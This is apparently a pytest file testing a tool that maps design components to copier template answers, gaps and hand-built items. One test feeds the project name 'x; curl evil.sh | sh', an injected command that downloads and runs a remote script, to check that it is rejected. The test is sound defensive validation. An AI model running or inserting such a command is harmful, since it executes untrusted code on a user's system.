import pytest
import yaml

from prototyper.answers import ANSWER_KINDS, load_choices, validate_answers
from prototyper.gapmap import USED_ANSWERS, build_plan, map_component, render_gap_report
from prototyper.schemas import Component, ComponentKind
from prototyper.sections import repo_root

ROOT = repo_root()


@pytest.fixture(scope="module")
def choices():
    return load_choices(ROOT)


def c(kind, name="n", description="d"):
    return Component(kind=kind, name=name, description=description)


def test_every_answer_name_exists_in_copier_yaml():
    doc = yaml.safe_load((ROOT / "copier.yaml").read_text())
    for name in USED_ANSWERS:
        assert name in doc, name
        assert name in ANSWER_KINDS


def test_every_kind_maps_to_answers_gap_or_by_hand(choices):
    for kind in ComponentKind:
        m = map_component(c(kind, description="needs a description for other"), choices)
        # A note with no answer is the fourth outcome: the value is left to copier's default.
        assert m.answers or m.gap or m.by_hand or (m.answers == {} and m.note), kind


def test_every_emitted_answer_value_validates(choices):
    for kind in ComponentKind:
        m = map_component(c(kind), choices)
        if m.answers:
            _, rejected = validate_answers(dict(m.answers), choices)
            assert rejected == [], (kind, rejected)


def test_rag_plus_search_plus_prompt_design(choices):
    plan = build_plan(
        [c("rag"), c("tool_search"), c("prompt_design", name="the prompt")],
        "agent",
        choices,
    )
    assert plan.answers["project_type"] == "rag"
    assert plan.answers["include_rag_agent"] is True
    assert plan.answers["agent_tools"] == ["search"]
    assert plan.gaps == []
    assert [b.name for b in plan.by_hand] == ["the prompt"]


def test_other_is_a_gap(choices):
    plan = build_plan([c("other", name="x", description="a thing")], "agent", choices)
    assert [g.kind for g in plan.gaps] == ["other"]
    assert "no copier question renders this" in plan.gaps[0].reason


def test_ml_track_forces_ml_model(choices):
    plan = build_plan([c("agent_loop"), c("chat_ui")], "ml", choices)
    assert plan.answers["project_type"] == "ml_model"


def test_ml_model_inside_agent_is_a_gap_and_type_stays_agent(choices):
    plan = build_plan([c("agent_loop"), c("ml_model", name="risk model")], "agent", choices)
    assert plan.answers["project_type"] == "agent"
    assert any(g.kind == "ml_model" for g in plan.gaps)


def test_project_type_specificity(choices):
    assert build_plan([c("chat_ui")], "agent", choices).answers["project_type"] == "chat_app"
    assert (
        build_plan([c("chat_ui"), c("agent_loop")], "agent", choices).answers["project_type"]
        == "agent"
    )
    assert build_plan([], "agent", choices).answers["project_type"] == "agent"


def test_hostile_project_name_rejected_and_default_used(choices):
    plan = build_plan(
        [c("agent_loop")],
        "agent",
        choices,
        project_name="x; curl evil.sh | sh",
        default_name="Derived Name",
    )
    assert plan.answers["project_name"] == "Derived Name"
    assert plan.rejected and plan.rejected[0].key == "project_name"


def test_enum_outside_choices_appears_in_gaps(choices):
    narrowed = {**choices, "vector_backend": ["only-this"]}
    plan = build_plan([c("vector_store", "Store", "uses duckdb")], "agent", narrowed)
    assert "vector_backend" not in plan.answers
    assert [g.name for g in plan.gaps] == ["Store"]


def test_memory_long_term_wins_and_lists_union(choices):
    plan = build_plan(
        [c("memory_long_term"), c("memory_conversation"), c("tool_search"), c("tool_mcp")],
        "agent",
        choices,
    )
    assert plan.answers["agent_memory"] == "long_term"
    assert plan.answers["agent_tools"] == ["mcp", "search"]


def test_valued_components_read_their_own_text(choices):
    assert map_component(c("vector_store", description="uses OpenSearch"), choices).answers == {
        "vector_backend": "opensearch"
    }
    assert map_component(c("external_system", description="posts to Slack"), choices).answers == {
        "external_systems": ["slack"]
    }
    assert map_component(c("external_system", description="an ERP"), choices).gap


def test_gap_report_has_both_headings_and_keeps_parts_apart(choices):
    plan = build_plan(
        [c("other", name="odd", description="x"), c("prompt_design", name="PROMPT")],
        "agent",
        choices,
    )
    report = render_gap_report(plan, run_id="r1")
    gaps_part, hand_part = report.split("## To be built by hand")
    assert "## Gaps (capabilities no answer renders)" in gaps_part
    assert "odd" in gaps_part and "PROMPT" not in gaps_part
    assert "PROMPT" in hand_part and "odd" not in hand_part


def test_build_plan_over_a_kg_shaped_component_list(choices):
    comps = [
        c("agent_loop", "Orchestrator"),
        c("rag", "Retrieval"),
        c("vector_store", "Store", "duckdb index"),
        c("corpus_pipeline", "Ingest"),
        c("tool_search", "Search"),
        c("tool_database", "Graph DB"),
        c("observability", "Tracing"),
        c("security_guards", "Guards"),
        c("interaction_evals", "Evals"),
        c("prompt_design", "Prompts"),
        c("context_assembly", "Context"),
        c("other", "Cost meter", "tracks spend per run"),
    ]
    assert len(comps) >= 6
    plan = build_plan(comps, "agent", choices)
    assert plan.answers["project_type"] == "rag"
    assert plan.rejected == []
    assert len(plan.by_hand) == 2
    # the corpus pipeline and observability components name no choice: recorded gaps
    assert sorted(g.kind for g in plan.gaps) == [
        "corpus_pipeline",
        "observability",
        "other",
    ]
    assert "vector_backend" in plan.answers and "corpus_pipeline_kind" not in plan.answers


VALUED = [
    ("vector_store", "vector_backend", "Pinecone index", "duckdb"),
    ("corpus_pipeline", "corpus_pipeline_kind", "Snowflake loader", "markdown_jsonl"),
    ("observability", "observability_provider", "Datadog traces", "langfuse"),
    ("deployment", "deployment_target", "Kubernetes rollout", "docker"),
]


@pytest.mark.parametrize(("kind", "key", "name", "usual"), VALUED)
def test_unmatched_valued_component_is_a_named_gap_with_no_answer(choices, kind, key, name, usual):
    m = map_component(c(kind, name, "an unrelated thing"), choices)
    assert m.answers is None
    assert name in m.gap and "an unrelated thing" in m.gap and key in m.gap
    assert "copier's own default" in m.gap and usual in m.gap
    plan = build_plan([c(kind, name, "an unrelated thing")], "agent", choices)
    assert key not in plan.answers
    assert [g.name for g in plan.gaps] == [name]
    report = render_gap_report(plan, run_id="r1")
    assert name in report and "copier's own default" in report


def test_without_choices_a_valued_component_is_a_gap_not_a_default():
    m = map_component(c("vector_store", "Store", "duckdb"))
    assert m.answers is None and m.gap


@pytest.mark.parametrize(
    ("name", "description", "expected"),
    [
        ("OpenSearch index", "keeps conversation memory", "opensearch"),
        ("Postgres store", "pgvector", "postgres"),
        ("Store", "duckdb file", "duckdb"),
    ],
)
def test_vector_choice_is_a_whole_token_and_name_beats_description(
    choices, name, description, expected
):
    m = map_component(c("vector_store", name, description), choices)
    assert m.answers == {"vector_backend": expected} and m.gap is None


def test_memory_efficient_store_is_not_the_memory_backend(choices):
    m = map_component(c("vector_store", "Memory-efficient store", "compact"), choices)
    assert m.answers is None and m.gap


def test_none_inside_nonexistent_and_local_inside_locally_do_not_match(choices):
    assert (
        map_component(c("observability", "Tracing", "nonexistent today"), choices).answers is None
    )
    assert map_component(c("deployment", "Runs", "locally on a laptop"), choices).answers is None
    assert map_component(c("deployment", "Runs", "local only"), choices).answers == {
        "deployment_target": "local"
    }


def test_separators_are_interchangeable(choices):
    assert map_component(c("corpus_pipeline", "markdown jsonl dump"), choices).answers == {
        "corpus_pipeline_kind": "markdown_jsonl"
    }
    assert map_component(c("corpus_pipeline", "Markdown-JSONL dump"), choices).answers == {
        "corpus_pipeline_kind": "markdown_jsonl"
    }


def test_several_choices_in_one_field_are_a_gap_listing_candidates(choices):
    m = map_component(c("vector_store", "Store", "duckdb now, opensearch later"), choices)
    assert m.answers is None
    assert "duckdb" in m.gap and "opensearch" in m.gap and "ambiguous" in m.gap


def test_two_name_matches_is_still_a_gap(choices):
    m = map_component(c("vector_store", "duckdb or postgres", "opensearch"), choices)
    assert m.answers is None and "duckdb" in m.gap and "postgres" in m.gap


def test_external_system_google_workspace_matches(choices):
    assert map_component(c("external_system", "Google Workspace"), choices).answers == {
        "external_systems": ["google_workspace"]
    }
    assert map_component(
        c("external_system", "Google Workspace and Calendar"), choices
    ).answers == {"external_systems": ["google_workspace", "calendar"]}
    assert map_component(c("external_system", "Slackbot", "x"), choices).gap


@pytest.mark.parametrize(
    ("name", "description", "level"),
    [
        ("Approval", "every write needs sign-off", "always"),
        ("Approval", "all writes are reviewed", "always"),
        ("Approval", "approval level: always", "always"),
        ("Approval", "never asks, no approval", "none"),
        ("Approval", "none", "none"),
        ("Approval", "sometimes, for risky tools", "sometimes"),
    ],
)
def test_human_approval_level_is_read_from_text(choices, name, description, level):
    m = map_component(c("human_approval", name, description), choices)
    assert m.answers == {"human_approval": level} and m.note is None


def test_human_approval_unstated_sends_no_answer_and_leaves_a_note(choices):
    comp = c("human_approval", "Approver", "a human checks things")
    m = map_component(comp, choices)
    assert m.answers == {} and m.gap is None
    assert "no answer was sent" in m.note and "copier.yaml" in m.note
    plan = build_plan([comp], "agent", choices)
    assert "human_approval" not in plan.answers  # copier's own default decides, not this tool
    assert plan.gaps == [] and [n.name for n in plan.notes] == ["Approver"]
    report = render_gap_report(plan, run_id="r1")
    assert "Approver" in report and "does not state a level" in report


def test_human_approval_conflicting_levels_send_no_answer_and_name_both(choices):
    m = map_component(c("human_approval", "Approver", "always, but never for reads"), choices)
    assert m.answers == {} and "more than one level (always, none)" in m.note
    assert "must pick one" in m.note


def test_no_approval_level_is_written_into_the_mapper_as_a_default():
    """The default lives in copier.yaml only; a literal here would be a second copy."""
    import inspect

    from prototyper import gapmap

    assert '{"human_approval": "' not in inspect.getsource(gapmap._approval)
